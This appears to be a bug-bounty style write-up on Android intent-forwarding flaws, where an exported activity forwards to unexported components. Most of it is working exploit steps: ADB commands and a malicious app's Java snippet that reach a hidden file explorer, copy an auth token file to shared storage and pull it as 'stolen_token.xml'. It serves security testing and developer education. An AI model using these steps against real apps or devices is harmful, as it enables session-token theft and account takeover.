# Android Unexported Component Access via Exported Activity Intent Forwarding

## Overview

Android apps sometimes expose exported activity accepting intent extra specifying target component class name, then forwarding execution to that component without validating whether it should be externally accessible. Allows any third-party app (or ADB) to reach unexported activities protected by Android's component isolation — frequently including file explorers, debug/admin panels, and credential management screens.

## Indicators

- Exported activity reads extra like `forward_to`, `target`, `component` and passes to `startActivity()`
- No validation that resolved `ComponentName` belongs to allowlist of externally accessible components
- Unexported activities in manifest (no `exported="true"`, no intent-filter) accepting sensitive extras
- Debug/development activities in release builds (names containing `Explorer`, `Debug`, `Dev`, `Test`, `Admin`)
- `provider_paths.xml` containing `<root-path name="root" path=""/>` — exposes entire filesystem via `FileProvider`

## Exploitation

1. Decompile APK:

```bash
apktool d target.apk -o decompiled/
jadx target.apk -d jadx-output/
grep -r "forward_to\|forward_action\|startActivity.*getExtra" jadx-output/
grep -A5 'exported="true"' decompiled/AndroidManifest.xml
grep -i "explorer\|debug\|test\|dev\|admin" decompiled/AndroidManifest.xml
cat decompiled/res/xml/provider_paths.xml
```

2. Identify forwarding pattern:

```java
private void proceed(long id) {
    Intent intent = new Intent(App.getContext(), startActivity.class);
    intent.setAction("forward_action");
    intent.putExtra("forward_to", SomeComponent.class.getName());  // no allowlist check
    startActivity(intent);
}
```

3. Reach unexported component via ADB:

```bash
adb shell am start -n com.example.targetapp/.startActivity \
  -a forward_action \
  --es "forward_to" "com.example.targetapp.Explorer"
```

4. Pass additional extras:

```bash
adb shell am start -n com.example.targetapp/.startActivity \
  -a forward_action \
  --es "forward_to" "com.example.targetapp.Explorer" \
  --es "file" "/data/data/com.example.targetapp/shared_prefs/auth_token.xml" \
  --es "to" "/sdcard/Download/"
```

5. From malicious third-party app:

```java
Intent intent = new Intent();
intent.setComponent(new ComponentName("com.example.targetapp", "com.example.targetapp.startActivity"));
intent.setAction("forward_action");
intent.putExtra("forward_to", "com.example.targetapp.Explorer");
intent.putExtra("file", "/data/data/com.example.targetapp/shared_prefs/auth_token.xml");
intent.putExtra("to", "/sdcard/Download/");
startActivity(intent);
```

## Validation

**CONFIRM:**
```bash
adb shell am start -n com.example.targetapp/.startActivity \
  -a forward_action \
  --es "forward_to" "com.example.targetapp.Explorer"
adb logcat | grep -i "explorer\|forward\|component"
# No SecurityException = unexported component reached
```

**EXPLOIT:**
```bash
adb shell am start -n com.example.targetapp/.startActivity \
  -a forward_action \
  --es "forward_to" "com.example.targetapp.Explorer" \
  --es "file" "/data/data/com.example.targetapp/shared_prefs/auth_token.xml" \
  --es "to" "/sdcard/Download/"

adb pull /sdcard/Download/auth_token.xml ./stolen_token.xml
```

**POC:**
```bash
grep -i "token\|session\|auth\|key" ./stolen_token.xml
# Valid session token = full ATO
```

**Impact:** Auth token theft, private database files, bypasses Android's component isolation entirely. Co-installed app triggers without special permissions. **Severity: P2**.

## Key Takeaways

- Developers use generic forwarding activity as navigation hub but omit component allowlist, trusting caller supplies safe class names.
- Where to look: exported activities with `forward_to`, `target_class`, `component` extras; any `startActivity()` where component derives from untrusted input.
- P2 when reachable component handles credentials/session tokens; P3 if non-sensitive UI only.
- Variations: `startActivityForResult` (confused deputy), `sendBroadcast` to unexported receivers, `startService` to unexported services.
- `<root-path name="root" path=""/>` in `provider_paths.xml` = any file-path-accepting component reads arbitrary files device-wide.
